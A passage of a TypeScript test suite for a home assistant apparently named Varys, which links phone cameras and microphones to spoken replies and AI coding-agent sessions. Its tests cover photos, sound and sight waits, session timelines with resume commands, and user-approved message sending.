    const { bus } = await setup();
    await expect(app?.control.look("phone", { spoke: true })).rejects.toThrow(
      "Look without spoke for the camera's picture now.",
    );
    bus.publish({ type: "user_said", deviceId: "phone", at, transcript: "what's this?" });
    await eventually(async () => {
      const still = await app?.control.look("phone", { spoke: true });
      expect(still?.jpeg).toEqual(new TextEncoder().encode("jpeg"));
      expect(still?.note).toMatch(
        /^The camera's picture from when the user last spoke, \d+ s ago\.$/,
      );
    });
  });

  it("gives the live picture for a sharp look when the camera can't take stills, and says so", async () => {
    await setup();
    const still = await app?.control.look("phone", { sharp: true });
    expect(still?.jpeg).toEqual(new TextEncoder().encode("jpeg"));
    expect(still?.note).toBe("This is the camera's live picture: it only sends small live frames.");
  });

  it("saves a photo in the photos folder, from the given or last active camera", async () => {
    const { bus, paths, lines } = await setup();
    // The fake camera only sends frames, so its newest frame is saved, and that is said.
    const photo = await app?.control.photo?.("phone");
    expect(photo).toEqual({
      path: expect.stringMatching(/photos[/\\]\d{4}-\d\d-\d\d_\d\d-\d\d-\d\d\.jpg$/),
      width: 0,
      height: 0,
      preview: Buffer.from("jpeg").toString("base64"),
      instead: "This camera only sends small live frames, so this is its live picture.",
    });
    expect(photo?.path.startsWith(paths.photos)).toBe(true);
    expect(await readFile(photo?.path ?? "", "utf8")).toBe("jpeg");
    expect(lines.at(-1)).toMatch(/^saved a photo: /);
    bus.publish({ type: "person_left", deviceId: "phone", at });
    await eventually(() => expect(app?.control.photo?.()).resolves.toMatchObject({ width: 0 }));
  });

  it("mirrors the log to the console and re-reads devices when told they changed", async () => {
    const activity: string[] = [];
    let notify = () => {};
    const { devices, watched } = await setup({
      overrides: {
        activity: (text) => activity.push(text),
        onDevicesChange: (listener) => {
          notify = listener;
          return () => {};
        },
        devicePollMs: 60_000,
      },
    });
    devices.list = [...devices.list, { id: "laptop", name: "Laptop" }];
    notify();
    await eventually(() => expect(watched).toEqual(["+phone", "+laptop"]));
    expect(activity).toContain("watching Laptop");
  });

  it("builds the console timeline with kinds, resume commands and token use", async () => {
    const timeline: (ActivityDetail & { text: string })[] = [];
    const counted: [string, TokenUsage | undefined][] = [];
    const usage = { inputTokens: 120, cachedTokens: 3000, outputTokens: 45 };
    const { bus, paths } = await setup({
      routines: { "walk-in": walkIn },
      reply: { ok: true, spoken: "Welcome back.", sessionId: "s-42", usage },
      overrides: {
        activity: (text, detail) => timeline.push({ text, ...detail }),
        usage: (agent, tokens) => counted.push([agent, tokens]),
      },
    });

    bus.publish({ type: "person_entered", deviceId: "phone", at });
    await eventually(() =>
      expect(timeline).toEqual(
        expect.arrayContaining([
          { text: "someone came in (seen by Kitchen phone)", kind: "seen" },
          {
            text: "walk-in finished",
            kind: "done",
            resume: `cd '${paths.agent}' && claude --resume s-42`,
          },
          { text: 'Varys: "Welcome back."', kind: "said" },
        ]),
      ),
    );
    expect(counted).toEqual([["claude-code", usage]]);
  });

  it("tells which sound a wait listens for, and what is close to a name that isn't one", async () => {
    const { app, lines } = await setup({
      routines: { beep: "---\non: microwave_oven\n---\nSay the food is ready.\n" },
      overrides: {
        sounds: {
          heardAs: (name) => (name === "microwave_oven" ? "Microwave oven" : undefined),
          soundsNear: (name) => (name === "microwave_beep" ? ["microwave_oven", "beep"] : []),
        },
      },
    });
    await settle();
    const heard = await app.control.when({ event: "microwave_oven", say: "Food's ready." });
    expect(heard).toMatchObject({
      event: "microwave_oven",
      lookout: "listening for Microwave oven",
    });
    expect(lines.join("\n")).toContain("waiting for microwave_oven (listening for Microwave oven)");
    const stop = await app.control.when({ event: "microwave_oven_stopped", say: "It's done." });
    expect(stop).toMatchObject({ lookout: "listening for Microwave oven to stop" });
    const near = await app.control.when({ event: "microwave_beep", say: "Food's ready." });
    expect(near).toMatchObject({ near: ["microwave_oven", "beep", "microwave_appeared"] });
    expect(near.lookout).toBeUndefined();
    await app.control.when({ event: "person_entered", say: "Hi." });
    expect(app.waitingFor().sort()).toEqual(
      ["microwave_beep", "microwave_oven", "microwave_oven_stopped", "person_entered"].sort(),
    );
  });

  it("tells which thing a wait watches for, and the thing close to a name that isn't one", async () => {
    const { app, lines } = await setup();
    await settle();
    const seen = await app.control.when({ event: "cat_appeared", say: "The cat's here." });
    expect(seen).toMatchObject({ lookout: "watching for a cat coming into view" });
    expect(lines.join("\n")).toContain(
      "waiting for cat_appeared (watching for a cat coming into view)",
    );
    const gone = await app.control.when({ event: "car_gone", say: "The car left." });
    expect(gone.lookout).toBe("watching for the last car leaving the view");
    const near = await app.control.when({ event: "phone_appeared", say: "Phone." });
    expect(near).toMatchObject({ near: ["cell_phone_appeared"] });
    const own = await app.control.when({ event: "lights_on", say: "Light." });
    expect(own.near).toBeUndefined();
  });

  it("lets a wait's run send its one message unasked after the user's yes, and asks about the rest", async () => {
    const heard = ["yes, send it", "no"];
    let decisions: string[] = [];
    let runId: string | undefined;
    const { bus, tts, lines } = await setup({
      overrides: {
        people: () => ["Anna"],
        listenForAnswer: async () => heard.shift() ?? "",
        agents: {
          "claude-code": {
            ...fakeAgent({ ok: true, spoken: "" }, "claude-code"),
            asksAloud: true,
            run: async (request) => {
              runId = request.runId;
              const ask = (toolName: string) =>
                app?.control.approve(
                  { toolName, toolInput: { to: "Anna" }, run: request.runId },
                  new AbortController().signal,
                );
              decisions = [
                (await ask("mcp__messages__send_message"))?.decision ?? "",
                (await ask("mcp__shop__checkout"))?.decision ?? "",
                (await ask("mcp__messages__send_message"))?.decision ?? "",
              ];
              return { ok: true, spoken: "Told Anna." };
            },
          },
        },
      },
    });
    const watch = await app?.control.when({
      event: "anna_arrived",
      action: "Text Anna that the door is open.",
      sendOk: true,
      by: "Claude",
    });
    expect(watch?.sendOk).toBe(true);
    expect(tts.spoken.map((spoken) => spoken.text).join(" ")).toBe(
      "When Anna gets here, I'll do this: Text Anna that the door is open. Should that message go out then without asking you again?",
    );

    bus.publish({ type: "custom", name: "anna_arrived", source: "camera", deviceId: "phone", at });
    await eventually(() => expect(decisions).toHaveLength(3));
    // The send goes out unasked; checking out is asked (and the user says no), and a second
    // send is asked too: nobody answers, which in a run is a no.
    expect(decisions).toEqual(["allow", "deny", "unclear"]);
    expect(runId).toBeDefined();
    expect(lines).toContain(
      "Claude sent without asking again, as the user said when setting the wait for anna_arrived: use messages send message, to Anna",
    );
    expect(app?.recent.digest()).toContain("sent without asking again");
  });

  it("waits for an event, then says the line and tells the session that waited", async () => {
    const sent: [string, string][] = [];
    const { bus, tts, lines } = await setup({
      overrides: {
        sendToSession: async (socket, text) => {
          sent.push([socket, text]);
          return { sent: true };
        },
      },
    });
    await app?.control.checkIn({ agent: { id: "a1", name: "Claude in app" }, folder: "/code/app" });
    await app?.control.status({
      folder: "/code/app",
      sessionId: "s1",
      state: "idle",
      socket: "/tmp/s1.sock",
      harness: "claude-code",
    });
    const watch = await app?.control.when({
      event: "doorbell",
      say: "Someone's at the door.",
      agent: { id: "a1", name: "Claude in app" },
    });
    expect(watch).toMatchObject({ event: "doorbell", by: "Claude in app" });
    expect(await app?.control.watches()).toHaveLength(1);

    bus.publish({ type: "custom", name: "knock", source: "microphone", deviceId: "phone", at });
    await settle();
    expect(sent).toEqual([]);

    bus.publish({
      type: "custom",
      name: "doorbell",
      source: "microphone",
      deviceId: "phone",
      data: "80% sure",
      at,
    });
    await eventually(() => {
      expect(tts.spoken.map((spoken) => spoken.text)).toContain("Someone's at the door.");
      expect(lines).toEqual(
        expect.arrayContaining([
          "waiting for doorbell for Claude in app, up to 12 h",
          "doorbell happened, which Claude in app was waiting for",
          "told Claude in app that doorbell happened",
        ]),
      );
    });
    expect(sent).toHaveLength(1);
    expect(sent[0]?.[0]).toBe("/tmp/s1.sock");
    expect(sent[0]?.[1]).toContain("heard a doorbell (doorbell on Kitchen phone, 80% sure)");
    expect(await app?.control.watches()).toEqual([]);
  });

  it("adds a finished agent session to the timeline with its resume command", async () => {
    const timeline: (ActivityDetail & { text: string })[] = [];
    await setup({ overrides: { activity: (text, detail) => timeline.push({ text, ...detail }) } });
    await app?.control.checkIn({
      agent: { id: "a1", name: "Claude in my app" },
      folder: "/home/alex/my app",
    });
    await app?.control.status({
      folder: "/home/alex/my app",
      sessionId: "abc",
      state: "waiting",
      event: "Stop",
      note: "Fixed the test.",
      harness: "claude-code",
    });
    expect(timeline.at(-1)).toEqual({
      text: "Claude in my app finished: Fixed the test.",
      kind: "done",
      resume: "cd '/home/alex/my app' && claude --resume abc",
    });
  });

  it("knows the sessions the agents' own lists show, and shelves the ones gone from them", async () => {
    let open = [
      { sessionId: "s1", folder: "/home/alex/my-game", state: "working" as const },
      {
        sessionId: "s2",
        folder: "/home/alex/site",
        state: "approval" as const,
        needs: "answer" as const,
      },
    ];
    // Whether the census was told a Claude Code session is open, so its list is read every poll.
    let knowsOpen = false;
    const { app: running, tts } = await setup({
      overrides: {
        readSessionLists: async (_signal, known) => {
          if (known?.("claude-code") === true) knowsOpen = true;
          return [{ harness: "claude-code", sessions: open, readAt: 0 }];
        },
        sessionPollMs: 20,
      },
    });
    await eventually(async () =>
      expect(await running.control.agents()).toMatchObject([
        { name: "my-game", state: "working" },
        { name: "site", state: "approval", note: "Has a question for you." },
      ]),
    );
    // No hook says a question out loud: Varys does, once, at the next pause (four seconds).
    await vi.waitFor(
      () =>
        expect(tts.spoken.map((line) => line.text)).toEqual([
          "site says: I have a question for you, waiting in the chat.",
        ]),
      { timeout: 10_000, interval: 20 },
    );
    open = open.slice(0, 1);
    await eventually(async () =>
      expect((await running.control.agents()).map((agent) => agent.name)).toEqual(["my-game"]),
    );
    expect(running.shelf.entries()).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ kind: "session", id: "s2", state: "ended" }),
      ]),
    );
    expect(knowsOpen).toBe(true);
  }, 15_000);

  it("keeps sessions on the shelf, and lists them again after a restart", async () => {
    await setup();
    await app?.control.status({
      sessionId: "g1",
      folder: "/home/alex/my-game",
      state: "idle",
      event: "SessionStart",
      harness: "claude-code",
    });
    await app?.control.status({ sessionId: "g1", state: "working", note: "Fix the jump." });
    await app?.stop();
    app = undefined;

    const { app: restarted } = await setup();
    expect(await restarted.control.agents()).toMatchObject([
      { id: "g1", name: "my-game", state: "working", note: "Fix the jump." },
    ]);
    expect(restarted.shelf.entries()).toMatchObject([
      {
        kind: "session",
        id: "g1",
        title: "my-game",
        state: "working",
        folder: "/home/alex/my-game",
      },
    ]);
  });

  it("counts and lists a voice request Varys ran", async () => {
    const timeline: (ActivityDetail & { text: string })[] = [];
    const counted: string[] = [];
    await setup({
      overrides: {
        activity: (text, detail) => timeline.push({ text, ...detail }),
        usage: (agent) => counted.push(agent),
      },
    });
    app?.ran("codex", { ok: true, spoken: "Done.", sessionId: "t-1" }, "voice request done");
    app?.ran("codex", { ok: false, spoken: "", error: "busy" }, "voice request done");
    expect(counted).toEqual(["codex"]);
    expect(timeline.at(-2)).toMatchObject({
      kind: "done",
      resume: expect.stringMatching(/&& codex resume t-1$/),
    });
    expect(timeline.at(-1)).toEqual({ text: "voice request done", kind: "done" });
  });

  it("stops listening to devices on stop", async () => {
    const { watched } = await setup();
    await app?.stop();
    app = undefined;
    expect(watched).toEqual(["+phone", "-phone", "closed"]);
  });
});
